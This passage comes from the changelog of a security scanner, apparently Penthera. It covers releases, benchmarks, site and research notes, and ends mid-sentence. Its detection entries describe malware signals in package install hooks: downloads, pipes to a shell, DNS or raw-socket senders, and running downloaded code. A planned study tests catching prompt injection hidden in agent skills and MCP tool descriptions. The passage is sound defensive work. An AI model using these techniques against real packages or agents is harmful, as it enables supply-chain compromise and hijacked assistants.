- Fixed: the `task-folder-open` finding now says what current VS Code does:
  `task.allowAutomaticTasks` defaults to `off`, yet a trusted workspace still
  gets a one-time notification, and Allow turns automatic tasks on for every
  trusted workspace.
- **The agent config check on every pull request, in one file.**
  `docs/examples/github-actions-agents.yml` runs
  `npx --yes penthera@2.0.0 agents` on pull requests and pushes to `main`,
  uploads SARIF to code scanning and stays report-only until you opt in to
  failing the job. `penthera init` offers to write it as
  `.github/workflows/penthera-agents.yml` when the repo has agent config. It is
  shown as a diff first and never committed.

### Detection

- **Provider keys in client JavaScript.** A URL scan now reads the scripts the
  home page loads from its own site (up to 10, 2 MB each) and reports provider
  keys left in them, such as one set in a `NEXT_PUBLIC_` or `VITE_` variable.
  Keys are shown masked. A Google key next to Firebase config is reported at
  low, because Firebase web keys are public by design. Scripts on other sites
  are never requested, and a redirect is followed only to the same site on
  https or with `www.`. Scripts past the first 10 or over 2 MB are not
  checked. Contributed by @divya-o.
- **Clerk secret keys, named as Clerk's.** Clerk's secret keys use the same
  `sk_live_` and `sk_test_` prefixes as Stripe's, so a leaked Clerk key was
  reported as a Stripe key, and a Clerk test key not at all. A key assigned to
  `CLERK_SECRET_KEY` (in `.env`, JSON or YAML) is now reported as a Clerk
  secret key: critical for a live key, high for a test key, which still opens
  the development instance and its users. Publishable keys (`pk_`) stay
  unreported. On the CredData dev half, precision and recall are unchanged.

### Changed

- **AI disclosure in commits is the `AI-Assisted` trailer alone.** A
  `Co-Authored-By` line for the AI is no longer required; the provenance check
  still rejects an AI co-author line without an `AI-Assisted` line.
  CONTRIBUTING, AGENTS.md and the generative AI page say so.
- **The plugin and the repo's MCP config pin a stable release.**
  `plugin/.mcp.json` and `.mcp.json` start `penthera@2.0.0`, not the release
  candidate. The docs and examples that pinned `penthera@1.8.1` or `latest` now
  pin 2.0.0. The internal audit accepts the newest stable pin in these two
  files while the package is a release candidate.
- **Docs: a GitHub Action snippet that is valid YAML.** `docs/commands/action.md`
  shows the action pinned to the v2.0.0 commit SHA, with its name in quotes.
  The name contains a colon, so the unquoted snippet on the Marketplace page
  fails to parse. The page also says that `mode: agents` runs `npm ci` for its
  one dependency. The README now shows "Start in 30 seconds" before the
  benchmark tables and drops the dated "new in 1.9.0" labels.
- **A smaller npm package.** The package no longer ships `CHANGELOG.md`.
  Nothing reads it at run time, and the full history stays on
  [GitHub](https://github.com/danoszz/penthera/blob/main/CHANGELOG.md). This
  takes the package from 2,570 KB to 2,445 KB unpacked (945 KB to 896 KB
  packed). Scans, rules and output are the same.
- **The first screen of [penthera.org](https://penthera.org) is now the live
  check.** "Is your site/app safe?" sits over the field and the Check button,
  with the title kept as the page's h1 in a small kicker above it. On the
  right, an example result card shows real output: the site's own passive
  check, run at build time against the test server in
  `tests/fixtures/mock-server.js` on loopback. Your result replaces that card
  in the same place. The left side then lists the next steps above the fold:
  Prompt to fix, `npx penthera <url>`, `npx penthera --repo .` and Star on
  GitHub. A clean result gets the same next steps. On a phone, Prompt to fix
  sits inside the card, and Star on GitHub stands in for the commands you
  would run on a laptop. The check itself is unchanged: passive, nothing
  stored, the same consent and slide to scan.
- Two new cookieless event labels, named in
  [docs/privacy.md](../docs/privacy.md): `copy {what: "repo-result"}` and
  `link {to: "github-star-result"}`, for the two new buttons next to a
  result. The live check's terms now say what is counted, as privacy.md does:
  that a check ran and whether it returned a report or an error, never the
  address, the score or anything you type.

### Fixed

- **The live-check terms now say what the page counts.** They said the page
  does not record that a check ran; it does send a cookieless count of checks
  (report or error), as the privacy page already said. It never records what
  was checked.
- **`penthera agents`: a git source counts as pinned only with a full commit.**
  An MCP server launched from `git+https://…`, `git+ssh://…`, `github:owner/repo`
  or `owner/repo` was treated as pinned. It now needs a full 40-character commit
  SHA (`#<sha>` for npm, `@<sha>` for uv and pip). A tag or a branch can be moved
  to other code, so `uvx --from git+https://…@v1.2` and `npx github:owner/repo#main`
  are reported as `mcp-unpinned`.
- **The Penthera skill pins its own CLI.** `skills/penthera/SKILL.md` and its
  preflight script run `npx -y penthera@2.0.0`, and `allowed-tools` pre-approves
  only that pinned command.

### Site

- **The blog is live: [penthera.org/blog](https://penthera.org/blog).** Two
  posts, approved 28 October: how we benchmarked Penthera against the free
  tools on a sealed half of each dataset, losses included, and what we learned
  scoring 10 free secret scanners on CredData, where Penthera came 2nd. Every
  number in them comes from `published.json` or a cited source, and the build
  checks it.
- **penthera.org/research/e20:** what the E20 study requests from a site, how
  to opt out with robots.txt, what is kept, and who to contact. It goes live
  before any study visit.
- **A research page: [penthera.org/research](https://penthera.org/research).**
  Every pre-registered study with its status (Registered, Running, Result or
  Draft), the result files, the case studies and the blog posts, newest first,
  each dated. The public benchmark is the featured card, with each rank given
  with its interval. The build reads it all from the repo and fails when a
  headline's source no longer says what the headline states. A study that says
  it is not registered is always shown as Draft. Also in the footer, the
  sitemap and `llms.txt`, as `/research.md` for agents.
- **Search and filters on /research.** The page opens on the newest six
  entries, with a button to show them all. Chips filter by type (studies,
  results, case studies, posts) and a study by status, each with its count,
  and a search box filters titles, summaries and study IDs as you type. A
  filtered view keeps its query in the URL, so you can share it. Without
  JavaScript, and for crawlers and agents, the page still lists every entry.
  Each study now appears once: E17 is one entry, with its 29 Oct re-run as a
  note.
- **E21, drafted and not registered:** would the free, offline rules have
  flagged known server-side bugs in open-source code before they were
  exploited? Vulnerable and fixed commits, scanned in local checkouts, no AI
  model run, $0. Candidate CVEs are listed for the maintainer to confirm.
- **One footer on every page, with a map of the whole site.** penthera.org's
  homepage, landing pages, Pro, Research, the benchmarks, the blog, Trust and
  Terms now end the same way: the theme switch, Star and Download, then every
  page in four groups (Product, Research, Trust, Elsewhere), a 1-bit dither
  ramp and the wordmark in polished steel. The map is built from the pages the
  build renders, so a new page or approved post appears by itself, and a test
  fails if a page is missing. /pro loses the line under its section labels and
  between its panels, and long links in blog posts no longer widen the page on
  a phone.
- **Pro is now an open experiment, and the landing page asks the question.**
  Penthera stays free and complete. A "Go Pro" plate on the landing page and
  the rewritten /pro ask whether teams need anything beyond the free agent,
  such as daily checks of what they shipped, weekly site checks and signed
  reports. The waitlist measures the answer: nothing is for sale, and no check
  moves behind a paywall. If there is a need, the income pays for
  maintenance, independent reviewers and outside experts who critique the
  rules ([GOVERNANCE.md](GOVERNANCE.md#money)). The README and the live
  check's result no longer point to Pro. The plate shimmers and catches the
  light under the pointer, and keeps still with reduced motion.
- **The home page states the problem on its own, and shows the dashboard in
  three steps.** "AI coding tools ship faster than anyone can check." now
  opens a section of its own on a flat grey, set tight in display type, with
  the pills, the lede, the two ways in and the 12-second loop below it. "See
  it work" drops the 80-second walkthrough video for three light-theme shots
  of `penthera ui` side by side: start a check, see what to fix first, and
  approve a fix as a diff. The shots come from the real dashboard with demo
  data (`site/tools/tour-shots.mjs`), cropped so each reads at a third of
  the page.
- **Blog figures show in the post.** The precision-recall plot in the secret
  scanner post and the dev-to-test plot in the method post are now inline,
  with alt text and a caption, served from `/blog/figures/`. They stay white
  plates in the dark theme too.
- **The home page is lighter on your machine, with the same look.** The
  dithered field in the hero draws at up to 60 frames a second while the
  pointer moves and 20 while it only drifts, instead of every display frame
  (120 on ProMotion screens), and skips the columns its mask hides. The metal
  plates' pointer light no longer forces a style pass per plate and only
  touches the plates it can reach. The bottom blur gives each of its six
  layers only the strip its mask shows, and is hidden once faded out. The
  12-second loop, the Go Pro plate's glow and the footer's LED pause off
  screen, and the LED breathes by opacity instead of repainting its glow. On the hero,
  main-thread time while idle drops from about 45% to about 6%.
- **A trust page: [penthera.org/trust](https://penthera.org/trust).** How
  Penthera itself is built and released, with a link for every claim: npm
  provenance from CI, a person approving every release, one runtime
  dependency, the weekly OpenSSF Scorecard, CodeQL on every pull request, no
  telemetry, and who runs penthera.org. It holds no certification and says
  so. From `docs/trust.md`, linked from every page footer.

### Docs

- **Before you publish an app an AI built.** A new page for people using app
  builders. It lists what Base44, Lovable, Replit and Netlify already check
  before publish, from their own docs. Then it shows how to add Penthera as a
  second check that runs on your own machine, with the exit codes to act on.
- **Readable page names on docs.penthera.org.** Each published docs page now
  carries its title, a short sidebar name and a one-line description in front
  matter, so the docs site shows "Set up" and "MCP server" instead of "Init"
  and "Mcp", and search engines get a description. The duplicate heading is
  gone; the Markdown mirror, llms-full.txt, /terms and /trust put the title
  back as a heading. Stale "1.9 release candidate" notes are removed from the
  docs index.
- **E14 step 2, the registered result: Penthera plus the free tools on the
  sealed test half.** Penthera 2.1.0-rc.2 with gitleaks and trufflehog finds
  11 points more CredData rows than Penthera alone (H1 holds) but loses 9
  points of precision, beyond the registered 0.02 margin (H2 fails). With
  Semgrep and CodeQL it finds 9 more of 64 SecBench.js bugs (H4 holds), at 4
  findings per package instead of 1. By the pre-registered rule, `--giants`
  keeps Penthera-first as its default. Every other tool matched its E11b
  numbers exactly before any combination was computed. In
  `bench/public/RESULTS.md` and the E14 pre-registration.
- **E17, a check that Penthera works unplugged.** A pre-registration and a
  runner that runs each offline command with the network blocked, twice, and
  once with it allowed, and compares the results. It also records the child
  processes a command starts, since the guard sees only Node. A manual
  workflow runs it on Ubuntu. The pilot found no outside connections and the
  same JSON every time; the evidence check's printed timestamp and URL scans
  without `--offline` are the exceptions, written up in
  `bench/offline/RESULTS.md`.
- **E17 registered result: no network at run time, same result every time.**
  On macOS and Ubuntu, repo scans, `agents`, `deps`, `brief`, evidence
  bundles and URL scans with `--offline` made no outside connections and gave
  the same result twice, and the same with the network blocked or allowed.
  The evidence check's printed timestamp is the one line that changes. Limits
  are in `bench/offline/RESULTS.md`: `git` runs outside the guard, and URL
  scans without `--offline` download the Retire.js database.
- **README and the trust page say what E17 showed,** for the commands that
  passed only, with its limits.
- **E20 draft protocol: how safe is the web's front door?** A passive check
  of the Tranco top 1000 and of the companies in the two most recent Y
  Combinator batches (E20b), with the live check's own rules, published as
  aggregates only. The maintainer's decisions of 29 Oct are in: lists fetched
  and hashed on registration day, a fixed rate of 4 sites at a time with a
  1 second pause, `User-agent: *` with `Disallow: /` honored as an opt-out,
  and a hand-written exclusion list (adult, gambling, health, government,
  sites of people at risk) hashed with the lists. Not registered yet, and
  nothing has been sent to any site. The runner, `bench/front-door/run.mjs`,
  works on loopback only until the protocol is registered and both the list
  and the exclusion list match the hashes recorded in it
  (`docs/research/prereg/E20-front-door.md`).
- **The live check's passive report takes study options:** skip referenced
  files, skip the secret rules, its own User-Agent and robots.txt name, and
  (for the study only) honor a robots.txt `*` group. The live check itself is
  unchanged.
- **E20 protocol, revision 2 (still a draft, nothing sent to any site).**
  Verified prior work and an honest list of what E20 adds; decision rules
  for every hypothesis, a Bonferroni-corrected family of 11 claims, a
  10-point smallest difference that matters and a power statement; the
  Menlo principles, measurement norms, Dutch, EU and US legal reasoning, a
  harm table and an incident plan; a self-review checklist in place of an
  outside review, listed as a limit. The runner now records decisions,
  a seeded bootstrap for the median, Benjamini–Hochberg q-values for
  secondary differences, a one-per-site sensitivity view and the hosting
  platform, and removes email addresses from raw records before they are
  written. An optional sub-measure (one linked login or app page, same site
  only, headers only) is in the runner and tested on loopback, and stays off
  until the maintainer adopts it.
- **Which ranked tools are barely in the contest, and what a malware flag
  means.** The README summary and the benchmark pages now name the ranked
  tools that score below 0.10 (on npm, 3 of the 5 others; on PyPI, 4 of 7),
  and say what share of Penthera's malware flags would be right if 1 package
  in 1,000 were malicious: about 2.7% on npm at the top of the false-alarm
  interval, 1.6% on PyPI at the measured rate (0.9% at the top). Exploratory,
  computed from `published.json`; the registered ranking is unchanged.
- **GOVERNANCE.md: who decides, how releases happen, and what happens if the
  maintainer stops.** One maintainer, part-time. The rules that don't move
  (rules decide, no run-time downloads, authorized targets only), sponsors
  buy no influence, every release approved by a person with two-factor
  authentication, and a plan for handing over or archiving.
- **Benchmark ranks now carry their rank interval.** Where a point rank is
  less sure than it reads, the README, penthera.org, the blog and the results
  files now say "1st of 6, tied 1st to 3rd" (npm), "1st of 8, tied 1st to
  3rd" (PyPI) and "1st of 8, tied 1st to 4th" (SecBench.js), with a note on
  what the range means. Secrets stays "2nd of 10": its interval is one place.
  The intervals come from an exploratory bootstrap done after the registered
  ranking (`bench/public/rank-intervals.json`); a test checks that each one
  contains the published rank and that the README matches what
  `publish.mjs` writes.
- **Secrets by F0.5 and F2.** Penthera is 2nd by F1, 1st by F0.5 (0.82
  against deepsecrets 0.80) and 2nd by F2 (0.68 against 0.77), computed from
  the published precision and recall.
- **E17 normaliser, a logged deviation.** The registered key pattern also
  removed `hasParams` and `deps.format`, which are analysis output. The
  runner now removes an exact list of volatile paths and reports the old
  pattern next to it. Re-run on macOS on 29 Oct 2026: same verdict. In
  `bench/offline/RESULTS.md` and § 9 of the E17 pre-registration.
- **The docs build as a Mintlify site.** `docs/docs.json` gives them the same
  five journeys as the docs index (new, AI coding tools, CI, auditors,
  research), in Penthera's colours. Mintlify's checker passes: three pages
  that MDX couldn't parse are fixed, and links that leave the docs folder now
  point to GitHub, so they work on GitHub and on the docs site alike.
  `references.md` now writes plain links instead of `<url>` autolinks.
- **The research notes and benchmark posts meet the project's research
  standard.** Each of the seven notes in `docs/research/` and the two posts in
  `blog/` now opens with its question, method, result and limits, and ends
  with how to reproduce it, threats to validity, APA references that link to
  [references.md](../docs/references.md), and a log of changes. 19 sources,
  each checked against its publisher, DOI, CVE record or author page on
  2026-10-29, were added to `docs/references.bib`. Three figures are drawn
  from data in the repository by `docs/research/figures/runtime-strings.mjs`
  and `blog/figures/make.mjs`. No result or number changed.
- **Every research protocol and result page now meets the same standard.**
  Each pre-registration (E1, E8, E10, E11, E11b, E14, E15, E17, E21) and both
  results pages open with an abstract: question, method, result or "no
  result yet", and limits. Registered protocols keep their registered text;
  the additions are dated and marked as added after registration. New:
  APA 7 citations for the statistics and datasets the studies use (20
  entries, each checked against Crossref, arXiv or the dataset's own
  repository), reproduction tables with commits, commands and licenses,
  "what the result means" sections, and revision logs. E11's notes correct
  CredData's code license (Apache-2.0, not MIT). Four figures, drawn by
  `node bench/public/figures.mjs` from committed data, show the E11
  hypotheses, the E11b secret and malware results, and the E14 arms.
- **An exploratory re-analysis of the public benchmarks, after the
  registered one.** [bench/public/RESULTS.md](../bench/public/RESULTS.md)
  adds intervals that resample CredData by repository, recall over every
  true row and every malicious package next to the registered in-scope
  recall, and a log of what each tuning pass on the dev half changed. No
  registered number, rank or verdict changes. `node bench/public/reanalysis.mjs`
  rebuilds it from the local per-item files, with no download.
- **A results-file checklist.** [docs/research/results-checklist.md](../docs/research/results-checklist.md)
  lists 19 reporting items from STARD 2015 and the ACM SIGSOFT Empirical
  Standards, each with where it lives in our files. A test checks that every
  results file links it or has an abstract, data and code, limits and
  changes.
- **Scope-free secrets recall on the site and blog.** The secrets benchmark
  page and the CredData post now say that, counted over every true
  credential row, Penthera's recall is 0.25 and it would place 5th by F1.
  The registered ranking counts in-scope rows and is unchanged.
- **E11b disclosures.** The npm malware table shows the rate over all
  `malicious_intent` packages next to the registered payload row. E11b's
  deviations log a fix that landed 15 minutes before the split was sealed
  (`litellm`) and the pass-limit question for library mode.
- **Fixed:** an unclosed entry in `docs/references.bib` had hidden one
  reference and shown another under the wrong anchor.
- **Two drafts for review: `penthera watch` and E15.** The watch spec
  describes re-checking what you shipped on a schedule in your own CI, against
  advisory data (CISA KEV, EPSS, npm and PyPI) that ships offline in signed
  packs with each release. The E15 pre-registration plans to measure whether
  static agent checks find prompt injection hidden in skills, rule files and
  MCP tool descriptions, and states in advance that plain persuasive text is
  expected to be missed. Neither is built or registered yet.
- **Penthera's daily notes on X are linked** from the README and the site
  footer (x.com/penthera_org). The footer link is counted like the other links,
  with the label "x-footer", as the privacy page lists.

## [2.1.0-rc.2] - 2026-10-28

### Added

- **The agent brief: one short reply for your AI assistant.** After a scan,
  assistants used to write their own summary of a long report, and had to sort
  out the noise themselves. The brief does that with rules: a verdict (`Fix
  now`, `Review` or `Nothing to fix`), then Act on, Check first, Likely noise,
  Not checked and Next. Hits in gitignored files, build output and test
  fixtures are grouped as likely noise, repeats collapse into one line, and
  every finding is counted once. A scan prints it when stdout is not a terminal
  (an agent calling the CLI; `PENTHERA_BRIEF=0` turns that off), or anywhere
  with `--brief`. Also in the JSON report (`brief`), as `--audience agent`, as
  the text of every MCP tool result, and merged across scans with `penthera
  brief repo.json deps.json agents.json`. The MCP server and the Agent Skill
  ask the assistant to keep the brief's sections and put its own view under
  "My read". See [docs/commands/brief.md](docs/commands/brief.md).

### Fixed

- **Fewer false findings in repo scans, and action plan steps that fit.** A
  run on a Next.js and FastAPI monorepo showed these, and each now has a test:
  - "Hardcoded password" no longer fires on style values (`pass:
    'text-emerald-400'`, `var(--success)`) or on a `pass` key next to `fail` or
    `warn`, which is a map of check outcomes. On the CredData dev half, recall
    and precision are unchanged.
  - The `eval` check skips folders git ignores and Next.js build folders under
    another name (`.next-dev`).
  - A Node.js advisory that names TLS gets the step "Upgrade the runtime", not
    "Fix the TLS configuration".
  - Keys in files git ignores get their own low step (check whether the file
    was shared), not "purge it from git history".
  - `eval`, `exec` and `innerHTML` findings get the code-execution step, not
    "Review and remediate this finding".
- **`penthera agents` says what a permission really allows.** A pre-approved
  script in `/tmp`, `/var/tmp` or `/dev/shm` is now its own rule,
  `permission-tmp-script`: any local process can replace the file. "With any
  arguments" now appears only when the grant has a `*` or no arguments, and an
  exact command such as `Bash(bash ./scripts/check.sh)` is no longer reported.
- **Reports leave out what does not apply.** Dependency and agent-config reports
  no longer print an empty OWASP WSTG table, and only URL scans show
  "Reachable".
- **The coverage ledger covers the `eval` check.** A new row says how many files
  it read, how many were over its size limit, and how many sat in folders it
  skips.
- **`--giants`: a private key two tools report is one finding.** Penthera
  reads a secret's value back from the reported line to merge it with other
  tools' findings, and a line inside a private key block has no value on its
  own, so gitleaks' and Penthera's report of the same key stayed apart. When
  either finding has no value, they now merge on file and line; two different
  values on one line still do not. Found in E14's dev half and logged as a
  deviation in its pre-registration.

### Site

- **/upkeep is now /pro: Penthera Pro, a security partner for software built with agents.** The page proposes rather than sells: the agent stays free, and Pro adds a person who sets it up with you, reads what it finds and does assessments when you need one, for $100–300 a month per team while we test. It scrolls sideways as you scroll down, opens with an ASCII header you can move through, shows its benchmark ranks against the free tools (from the same data as /benchmarks), and has a small calculator for what security costs your team now. The waitlist and the calculator only fill in an email you send: nothing is stored on penthera.org. `/upkeep` redirects to `/pro`.

### Docs

- **E14 step 1, the dev half: Penthera plus the free tools.** A new harness,
  `bench/public/giants.mjs`, reruns gitleaks, trufflehog, Semgrep and CodeQL
  through E11b's pinned runners, keeps their per-item hits, and builds the
  pre-registered arms with the merge code `--giants` ships. On the dev half
  every tool reproduces its E11b numbers. The union finds 2.6 points more
  CredData rows at about 12 points less precision (11 before the secret-merge
  fix; the precision test fails either way), and two more SecBench.js
  vulnerabilities while the median findings per package goes from 1 to 4; the test half is
  untouched. Results and the logged deviations are in `bench/public/RESULTS.md`
  and the E14 pre-registration.
- **Roadmap: upkeep in your own CI, this month.** `penthera watch` on a schedule
  in the GitHub Action, a readable evidence report, `verify` for more AI
  reviewers, offline new-CVE alerts with KEV and EPSS, a fresh-malware holdout,
  and setup pages per agent. The roadmap also lists 2.1.0-rc.1 on npm's `next`
  tag.

## [2.1.0-rc.1] - 2026-10-27

### Added

- **`--giants`: run the free scanners you already have, in one report.** After
  its own scan, Penthera runs the tools installed on your machine (gitleaks,
  TruffleHog, Semgrep with your local rules, osv-scanner, Trivy and Checkov
  for `--repo`; nuclei with your templates and the ZAP baseline for a URL)
  and folds their findings into the terminal report, JSON, Markdown, SARIF
  (one run per tool) and the evidence bundle, each labelled with the tool, its
  version and its rule. `--with` and `--without` pick tools,
  `--giants-online` adds pip-audit and TruffleHog key verification, and
  `penthera giants` lists what you have. A new "Coverage by area" table says
  which areas another tool covered; an area with no tool is "not covered",
  never clean. Nothing is downloaded or installed: tools come from `PATH`
  outside the scanned project, run without a shell, with a timeout, an output
  cap, a minimal environment and, on macOS and Linux where available, the
  network denied. CodeQL runs only with `--with codeql`, after a licence
  notice. Other tools' critical and high findings count toward the exit code
  unless the policy file says `giants.failOn: never`; the new `giants` policy
  key can also require, limit or forbid tools. The default merge is
  Penthera-first until experiment E14 reports, and no accuracy claim is made
  for the combination before then. Docs: `docs/commands/giants.md`.

### Changed

- **The Claude Code plugin now installs from a small `plugin/` folder.** It holds
  the Penthera skill, the pinned MCP server, a README, the licence and an icon,
  and nothing else: no `package.json`, no `bin/`, no test fixtures. It is also
  the folder Anthropic's plugin directory reviews. The skill now pre-approves only
  Penthera's own commands (`penthera`, `npx -y penthera`, `npx --no-install
  penthera`) and reading files; Claude asks before it edits a file or runs
  anything else. A test keeps the folder's copy of the skill identical to
  `skills/penthera`.

### Fixed

- **The GitHub Action's `mode: deps` exited before scanning on every release
  from 1.5.0 to 2.0.0, and the job reported success with no PR comment and no
  SARIF.** No dependency was checked in those runs. If you use `mode: deps`,
  move your pin to 2.1.0-rc.1 or later. The cause: the CLI loaded the `yaml`
  package on every command, and the action's checkout has no `node_modules`.
  The resulting `ERR_MODULE_NOT_FOUND` exits 1, which the action read as
  "findings". Deps and URL scans no longer load `yaml`. The action now fails
  the job when Penthera writes no report. Tests cover both: an action run that
  writes no report fails, and deps and URL scans run from a copy without
  `node_modules`.
- **`penthera init` pins the workflow to v2.0.0**, the newest stable release
  before this one, not v1.6.1. v2.0.0 still has the `mode: deps` problem
  above, so move that pin to 2.1.0-rc.1 or later. A test fails when the pin
  falls behind `CHANGELOG.md`.
- **Nothing unread is reported as clean.** When packages in the lockfile are not
  installed or cached, `penthera deps` says how many were not read and how to
  read them (`npm ci --ignore-scripts`). It prints "Not checked" instead of
  "Clean scan" when it read none. `init` grades that area `–`, not `A`. The PR
  comment says "N of M packages scanned".
- **No arguments without a terminal** (an agent, CI, a pipe) prints three
  commands to run, `init --yes --dry-run`, `init --yes` and `--repo .`, instead
  of an error and 150 lines of help. The exit code is still 2.
- **`--giants` names what ran.** "Running gitleaks..." shows only for a tool
  that is installed. A missing tool is listed as `not installed`, with its
  install command. An area where Penthera's own rules read files is "covered",
  and the row says what Penthera read, for example `Penthera (7 files)`.
- **The owner report no longer says every serious finding is "things an
  attacker could use today".** It says "if they are real", and it says how many
  sit in test or fixture files.

### Site

- **Share images of the public benchmarks.** `scripts/media/` now makes the
  benchmark cards in Instagram square and story sizes, scatter charts of the
  results, and a light set: a branded main image, paper-style figures with 95%
  Wilson intervals, and screenshots of the CLI, the local dashboard and
  penthera.org. Every number comes from `bench/public/published.json`.
- **The public benchmarks have their own pages.** [penthera.org/benchmarks](https://penthera.org/benchmarks)
  and one page each for secrets, npm malware, PyPI malware and JavaScript
  injection bugs, built from `bench/public/published.json` when the site is
  built. Each page shows every tool with its rank, score, 95% interval and
  counts, the tools that were not ranked and why, where another tool does
  better than Penthera, and the limits first. Each carries schema.org Dataset
  markup, a Markdown copy for agents and its own share card.
- **The homepage says what Penthera is in its title and description**, and its
  benchmark cards link to the pages. The sitemap dates every URL.
- **`llms.txt`, `llms-full.txt` and `/index.md` lead with the four public
  rankings.** The bundled lab numbers are labelled as regression checks.
- **`docs/compare/README.md` no longer says no page compares detection.** It
  points to the public benchmark and says which of the compared tools are in it.
- **A blog, built from Markdown in `blog/`.** Posts publish only once Daan sets
  `approved:` to a date; a draft is checked and never shipped. Published posts
  get `/blog`, an Atom feed at `/blog/feed.xml`, BlogPosting markup, sitemap
  and `llms.txt` entries, and a footer link. Numbers in a post come from
  `published.json` as placeholders, or must appear in its listed sources. Two
  drafts wait for review: how the benchmark was run, and the secret-scanner
  results.
- **penthera.org counts checks and installs, without cookies.** Vercel Web
  Analytics now records a few named events: a check ran (report or error), a
  copy button was used (which one), a link to GitHub or npm was followed. An
  event carries its name and one fixed label, never the URL or host checked,
  the score, or anything typed. [Privacy](docs/privacy.md) says so, and a test
  keeps it that way.

- **Penthera Upkeep, in validation: a waitlist page.** [penthera.org/upkeep](https://penthera.org/upkeep)
  describes a possible paid service (scheduled checks, fix pull requests a
  person approves, a monthly evidence report) with the prices being tested.
  Joining is an email to daan@penthera.org, so the site stores nothing. The
  free tool stays complete and MIT; nothing is taken out of it. The live check
  result and the README link to it.

### Docs

- **Research plan: E15 as a candidate experiment.** It measures whether
  Penthera's agent audit catches indirect prompt injections hidden in skills,
  rule files and MCP tool descriptions, using the 95 attacks released with a
  2026 public red-teaming competition, and how often it flags normal files.
  The expected limit is stated in advance: hidden and obfuscated payloads are
  caught; plain persuasive text is not.
- **Roadmap: three new checks and a wider benchmark field.** Supabase tables
  without row-level security; known vulnerabilities ranked by CISA's Known
  Exploited Vulnerabilities list and EPSS, shipped as data in the signed rule
  packs so ranking stays offline; Python code rules moved up, parsed with
  Python's syntax tree. E13's field includes every free tool in scope that runs
  offline, newer ones such as StingWard too, whatever their result.
- **Roadmap: one first pass, with the best free tools.** Penthera will run the
  free scanners you already have (gitleaks, trufflehog, Semgrep, osv-scanner,
  pip-audit, trivy, checkov, nuclei, ZAP) where they are better or cover more,
  and fold their findings into one report. Experiment E14 tests whether the
  combination beats each tool alone. Bundling or auto-installing other
  scanners is listed as not planned.
  The spec (`docs/research/spec-giants.md`) is approved and E14 is
  pre-registered, before any code or combined count.

## [2.0.0] - 2026-10-25

Everything in [2.0.0-rc.1](#200-rc1---2026-10-25) below, plus:

### Fixed

- **No more password alarms in translation files.** A translation's
  `"password": "Passwort"` is the word in another language, not a secret.
  Files under an `intl/` folder, and files named for a language and region
  (`de-DE.json`, `pt_BR.yml`), now get only the fixed-shape rules, as `locales/`
  and `i18n/` already did. Found by running the release candidate on ten real
  open-source apps: one of them went from 24 high findings to 7.

### Site

- **Copied commands always install.** While main carries a release candidate,
  the site and its mirrors pin the latest stable release instead of a version
  npm doesn't have yet.

### Docs

- **Penthera in your coding tool:** one page with the setup for Claude Code,
  Cursor, VS Code, Codex, Gemini CLI, Antigravity, Windsurf, Cline, Zed,
  JetBrains, Kiro and Continue, and the two routes for browser app builders
  (Lovable, Bolt, Base44, Replit, v0): the live check on the published URL, and
  GitHub sync plus the CLI or the Action. The site's Get started section has a
  new fold for app builders.

## [2.0.0-rc.1] - 2026-10-25

### Upgrading from 1.9

2.0 is a major version because the default scan finds more, so a CI gate that
passed on 1.9 can fail after the upgrade. Nothing was removed.

- The secret scan reads more files: key files, PHP, C#, `.properties`,
  `.conf`, `.xml`, Terraform state, and docs (fixed-shape rules only).
- Library mode turns on by itself for a publishable npm package (`main`,
  `exports` or `bin`, not `private`, no app framework). Turn it off with
  `--no-library`.
- New malware signals in `penthera deps`: code that runs what it downloads,
  HTTP tarball dependencies, Python code that runs at import time.
- A secret finding lists every line it hit (`lines` in JSON, `relatedLocations`
  in SARIF). Finding ids are unchanged, so baselines keep working.

Why: on a sealed half of four public datasets, 2.0 ranks #1 of the free tools
on npm and PyPI malware, tied #1 on JavaScript library injection bugs and #2
on leaked secrets ([results](bench/public/RESULTS.md)).

### Added

- **Library mode for `--repo`: the parameters of exported functions count as
  untrusted.** A shell command built from one is reported as
  `command-injection` at `potential` confidence and severity high; a function
  that only runs its argument is reported at medium, with the note that callers
  must not pass untrusted input. It turns on by itself for a publishable
  `package.json` (an entry point, not private, no app framework), or with
  `--library`; `--no-library` turns it off. On the SecBench.js dev half,
  command-injection recall went from 0 of 49 to 40 of 49 (0.82, 95% CI 0.69 to
  0.90); it flagged none of 150 benign npm packages and nothing new in 16 app
  repositories ([scan.md](../docs/commands/scan.md#library-mode-scanning-a-package)).
- **More shell and eval shapes in every repo scan.** `exec` under any binding
  of `child_process` (`cp.exec`, `child_process_1.exec`, `{ exec: run }`,
  `promisify(exec)`, Babel's `(0, _cp.exec)`), shelljs `exec`, `spawn`,
  `execFile` and execa with a `shell` option or `sh -c`, indirect
  `(0, eval)(x)`, and `new Function` with a dynamic body in any argument. A
  regex literal that contains a quote no longer hides the code after it from
  the sink check.
- **Gemini CLI extension.** `gemini extensions install
  https://github.com/danoszz/penthera` adds Penthera's MCP server, pinned to
  1.9.0, from `gemini-extension.json`. The internal audit keeps its version in
  sync.
- **README:** a stat strip, one real before/after (penthera.org from 95 to 100
  with two DNS records), npm downloads, stars and star history, and the Claude
  Code plugin and Gemini CLI install routes.

### Detection

- **Library mode follows one helper call and values kept on `this`.** When an
  exported function passes a parameter to a named function in the same file,
  that function's parameter is followed too, one call deep, and the finding
  names the helper. A parameter a constructor or setter stores on `this` is
  followed into the other methods of the same class or prototype, and so is an
  instance an exported factory returns (`return new Stat(dir)`). Members copied
  onto `exports` in a `for...in` loop or with `Object.assign(module.exports,
  api)` count as exported. On the SecBench.js dev half, command-injection
  recall went from 40 to 46 of 49 (0.94, 95% CI 0.83 to 0.98), with no new finding in 150 benign npm packages or 16 app
  repositories ([scan.md](../docs/commands/scan.md#library-mode-scanning-a-package)).
- **One long line no longer hides a file from the code-sink check.** A file is
  skipped as minified only when lines over 5,000 characters hold more than half
  of it, so a generated parser with one long table line is read. On the
  SecBench.js dev half, code-injection recall went from 10 to 11 of 16 (0.69,
  95% CI 0.44 to 0.86).
- **`penthera deps` reads more of what an install hook runs.** It checks the
  command strings inside the file a hook runs (downloads, pipes to a shell,
  DNS or raw-socket senders), follows one hop to a script that file starts
  (`spawn("node", [file])`, `fork(file)`), treats `require()` of a decoded
  module name as obfuscation, and reads `process["env"]` like `process.env`.
  Running a shell from a hook is still not risky on its own: build hooks do
  that all the time.
- **New finding: a package that runs code it downloads.** A network call
  whose response reaches `eval`, `Function` or `vm` a few lines later is
  reported at high severity, with no install hook needed. A distance limit
  keeps a fetch helper and a template compiler in one bundle apart, and a
  module loader that tags the script with `sourceURL` is not counted.
  `Function.constructor(...)` now counts as dynamic code, and a whole copy of
